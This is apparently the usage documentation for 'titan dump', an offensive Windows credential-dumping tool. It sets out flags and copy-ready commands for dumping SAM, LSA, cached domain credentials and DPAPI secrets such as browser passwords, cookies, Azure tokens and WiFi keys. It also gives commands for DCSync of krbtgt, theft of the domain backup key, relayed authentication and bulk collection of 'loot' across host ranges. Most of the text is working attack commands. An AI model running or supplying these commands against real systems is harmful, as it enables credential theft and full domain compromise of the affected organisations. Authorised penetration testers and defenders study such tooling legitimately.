# titan dump

Secretsdump-style credential dumping via Titanis Reg, Dsrep, Smb2Client, Wmi.  
No LSASS touch. RemoteRegistry is started automatically if stopped/disabled and restored on exit.

## Flags

### Target
| Flag | |
|---|---|
| `-t HOST` | Single target |
| `-f FILE` | File of hosts — one per line, supports CIDR and dash ranges (`10.0.0.1-10`) |
| `-j N` | Parallel threads for `-f` mode (requires `-o`) |

### What to dump
| Flag | |
|---|---|
| *(default)* | SAM + LSA |
| `-A / --all` | SAM + LSA + DCC2 + DPAPI |
| `--sam` | SAM hashes |
| `--lsa` | LSA secrets + service account passwords |
| `--cache` | DCC2 cached domain credentials |
| `--dpapi` | Full DPAPI dump (see below) |
| `--ntds` | DCSync via MS-DRSR |
| `-just-dc-user USER` | DCSync single user (implies `--ntds`) |
| `--backupkey` | Extract domain DPAPI backup key from DC → saves `.pem` |

### DPAPI options
| Flag | |
|---|---|
| `--dpapi-backupkey FILE` | Use domain backup key `.pem` to decrypt domain user masterkeys |

### Output
| Flag | |
|---|---|
| `-o DIR` | Write per-section files to directory |
| `-v` | Verbose — shows binary invocations and stderr |

---

## DPAPI — what gets dumped

| Source | Protocol |
|---|---|
| Chrome / Edge / Brave passwords | Smb2Client |
| Chrome / Edge / Brave cookies | Smb2Client |
| Windows Credential Manager | Smb2Client |
| WiFi profiles (WPA/WPA2 PSK) | Smb2Client |
| Azure AD / WAM tokens (`.tbres`) | Smb2Client |
| RDCMan saved credentials | Smb2Client |
| SCCM NAA + collection vars + TS env vars | Wmi |

Chrome 127+ App-Bound Encryption (APPB) is handled offline using machine masterkeys — no IElevator needed.

---

## Examples

### SAM + LSA (default)
```bash
titan dump ECORP/user:'pass'@192.168.15.40
titan dump -u user -d ECORP -hashes :NThash -t 192.168.15.40
```

### Everything
```bash
titan dump -A -u user -d ECORP -p 'pass' -t 192.168.15.40
```

### DCSync
```bash
titan dump --ntds -u user -d ECORP -p 'pass' -dc-ip 192.168.15.40 -t 192.168.15.40
titan dump --ntds -just-dc-user krbtgt -u user -d ECORP -p 'pass' -dc-ip 192.168.15.40 -t 192.168.15.40
```

### DPAPI — local accounts
```bash
# NT hashes cover local account masterkeys automatically
titan dump --dpapi -u user -d ECORP -p 'pass' -t 192.168.15.40
```

### DPAPI — domain accounts (two-step)
```bash
# Step 1: pull backup key from DC
titan dump --backupkey -u user -d ECORP -p 'pass' -t 192.168.15.40
# → saves 192.168.15.40_dpapi_bk.pem

# Step 2: dump DPAPI on any target using that key
titan dump --dpapi --dpapi-backupkey 192.168.15.40_dpapi_bk.pem \
    -u user -d ECORP -p 'pass' -t 192.168.15.42
```

### Kerberos / ccache
```bash
KRB5CCNAME=Administrator.ccache titan dump -k -no-pass -t dc01.ecorp.local
titan dump -k --ccache Administrator.ccache -t dc01.ecorp.local

# With DPAPI
KRB5CCNAME=Administrator.ccache titan dump -k -no-pass --dpapi -t 192.168.15.42
```

### ntlmrelayx --socks relay
```bash
proxychains titan dump -u administrator -d ECORP --no-pass -t 192.168.15.40
proxychains titan dump -u administrator -d ECORP --no-pass --ntds -t dc01.ecorp.local
```

### Bulk hosts
```bash
titan dump -u user -d ECORP -p 'pass' -f hosts.txt -o ./loot/ -j 4
```

---

## Output files (when `-o` is used)

```
<host>_dump_sam.txt
<host>_dump_lsa.txt
<host>_dump_cache.txt
<host>_dump_dpapi.txt
<host>_dump_ntds.txt
<host>_dump_ntds_hashes.txt   ← NT hashes only, hashcat -m 1000
<host>_dump_all.txt
```
